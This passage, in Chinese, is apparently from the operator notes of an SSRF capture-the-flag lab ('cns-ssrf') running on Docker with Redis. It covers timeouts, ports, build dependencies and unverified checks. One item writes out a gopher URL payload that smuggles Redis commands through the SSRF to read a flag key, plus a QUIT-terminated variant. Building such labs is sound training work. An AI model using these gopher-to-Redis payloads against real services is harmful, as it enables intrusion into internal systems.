4. **gopher 单 GET 依赖 Redis 空闲超时**：compose 中 Redis 使用 `--timeout 1`，使只发送一条 GET 的负载可正常结束。若调整该参数，需要改用追加 `QUIT` 的负载（`...%0D%0AQUIT%0D%0A`）或重新验证 curl 超时处理；修改后请重跑 `scripts/smoke_test.py`。文档与脚本使用 `gopher://redis:6379/_GET%20range%3Aflag%0D%0A`。
5. **构建期依赖网络**：Docker 多阶段构建需要访问 Maven Central 与 Ubuntu 软件源；离线部署需预热基础镜像与依赖缓存。构建完成后的运行与正常功能验证不依赖外部网络，正常功能用内置演示文档、首页与 `/healthz` 即可测试。
6. **宿主端口冲突**：契约默认 `HOST_PORT=8080`；若同一宿主已运行其他场景（例如本机 sqli 场景占用 8080），请用 `HOST_PORT=18004` 等项目隔离端口，并用不同 `-p` 项目名。交付验证使用 `HOST_PORT=18004`、项目名 `cns-ssrf`，容器名为 `cns-ssrf-app-1`、`cns-ssrf-redis-1`。
7. **截图与平台信息**：题面、Hint、分值、Flag 提交由平台承载，页面只保留业务功能；界面截图见 `docs/evidence/01-link-preview.png`。
8. **已知未验证项**：`/verify` 在 Redis 不可用时的 503 分支仅在代码层实现，本次未主动停止 Redis 触发；外部互联网页面/HTTPS 抓取未验证（正常功能已通过自托管页面验证）。详见验证报告第 9 节。
